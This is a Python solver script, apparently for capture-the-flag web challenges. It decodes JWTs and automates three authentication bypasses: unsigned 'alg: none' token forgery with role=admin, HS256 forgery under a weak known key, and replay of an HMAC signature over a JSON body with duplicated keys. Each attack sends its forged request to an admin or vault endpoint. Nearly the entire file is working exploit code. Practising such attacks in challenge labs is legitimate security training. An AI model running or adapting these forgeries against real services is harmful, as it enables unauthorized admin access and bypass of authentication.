#!/usr/bin/env python3
"""
solve_tokens.py -- session-token / MAC challenge helpers.

Decode a JWT:
    python3 solve_tokens.py decode --token eyJ...

`alg: none` bypass (token_of_trust-style): log in, read the token, forge an
unsigned one with role=admin, and use it:
    python3 solve_tokens.py jwt-none --login http://host:50009/login \
        --admin http://host:50009/admin --set role=admin

Forge an HS256 token when the key is known/weak:
    python3 solve_tokens.py jwt-hs256 --token eyJ... --key secret --set role=admin

HMAC duplicate-key reinterpretation (signed_sealed_misinterpreted-style): fetch
the signed request, resend a duplicated-key body with the SAME signature:
    python3 solve_tokens.py hmac-dup --challenge http://host:50007/challenge \
        --vault http://host:50007/vault
"""
import sys, os, json, argparse
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import advcrypto as A
import weblib as W


def _parse_sets(pairs):
    out = {}
    for p in pairs or []:
        k, _, v = p.partition("=")
        out[k] = v if not v.isdigit() else int(v)
    return out


def _apply(payload, kv):
    for k, v in kv.items():
        if v in ("true", "false"):
            v = v == "true"
        payload[k] = v
    return payload


def cmd_decode(a):
    hdr, pl, sig, _ = A.jwt_decode(a.token)
    print("header : %s" % json.dumps(hdr))
    print("payload: %s" % json.dumps(pl))
    print("signature(%d bytes): %s" % (len(sig), sig.hex()))
    return 0


def cmd_jwt_none(a):
    status, body = W.get(a.login)
    print("[*] login %s -> %s" % (a.login, body[:200]))
    token = a.token
    if not token:
        try:
            obj = json.loads(body)
            for k, v in obj.items():
                if isinstance(v, str) and v.count(".") == 2:
                    token = v; break
        except ValueError:
            for m in __import__("re").finditer(r"[\w-]+\.[\w-]+\.[\w-]*", body):
                token = m.group(0); break
    if not token:
        print("[-] no token found; pass --token"); return 1
    hdr, pl, sig, _ = A.jwt_decode(token)
    print("[*] original payload: %s" % json.dumps(pl))
    payload = _apply(dict(pl), _parse_sets(a.set))
    forged = A.jwt_forge_none(payload)
    print("[*] forged (alg=none) token: %s" % forged)
    status, body = W.get(a.admin, headers={a.header: a.prefix + forged})
    print("[*] admin %s -> %s\n%s" % (a.admin, status, body))
    flag = W.find_flag(body)
    print("[+] FLAG: %s" % flag if flag else "[-] no flag in admin response")
    return 0 if flag else 1


def cmd_jwt_hs256(a):
    hdr, pl, sig, _ = A.jwt_decode(a.token)
    payload = _apply(dict(pl), _parse_sets(a.set))
    forged = A.jwt_hs256(payload, a.key)
    print("[*] forged token: %s" % forged)
    if a.admin:
        status, body = W.get(a.admin, headers={a.header: a.prefix + forged})
        print("[*] %s -> %s\n%s" % (a.admin, status, body))
        flag = W.find_flag(body)
        print("[+] FLAG: %s" % flag if flag else "[-] no flag")
        return 0 if flag else 1
    return 0


def cmd_hmac_dup(a):
    status, body = W.get(a.challenge)
    print("[*] challenge -> %s" % body[:300])
    try:
        sig = json.loads(body)["signature"]
    except Exception:
        print("[-] no signature in challenge response"); return 1
    payload = a.body
    print("[*] resending with duplicated keys: %s" % payload)
    status, body = W.post(a.vault, payload, headers={a.header: sig,
                         "Content-Type": "application/json"})
    print("[*] vault %s -> %s\n%s" % (a.vault, status, body))
    flag = W.find_flag(body)
    print("[+] FLAG: %s" % flag if flag else "[-] no flag in vault response")
    return 0 if flag else 1


def main():
    ap = argparse.ArgumentParser(description="token / MAC challenge solver")
    sub = ap.add_subparsers(dest="cmd", required=True)

    d = sub.add_parser("decode"); d.add_argument("--token", required=True)

    jn = sub.add_parser("jwt-none")
    jn.add_argument("--login", required=True)
    jn.add_argument("--admin", required=True)
    jn.add_argument("--token", default=None)
    jn.add_argument("--set", action="append", help="payload override k=v")
    jn.add_argument("--header", default="Authorization")
    jn.add_argument("--prefix", default="Bearer ")

    jh = sub.add_parser("jwt-hs256")
    jh.add_argument("--token", required=True)
    jh.add_argument("--key", required=True)
    jh.add_argument("--admin", default=None)
    jh.add_argument("--set", action="append")
    jh.add_argument("--header", default="Authorization")
    jh.add_argument("--prefix", default="Bearer ")

    hm = sub.add_parser("hmac-dup")
    hm.add_argument("--challenge", required=True)
    hm.add_argument("--vault", required=True)
    hm.add_argument("--body", default='{"action":"view","role":"admin","role":"user"}')
    hm.add_argument("--header", default="X-Signature")

    args = ap.parse_args()
    return {"decode": cmd_decode, "jwt-none": cmd_jwt_none,
            "jwt-hs256": cmd_jwt_hs256, "hmac-dup": cmd_hmac_dup}[args.cmd](args)


if __name__ == "__main__":
    sys.exit(main())
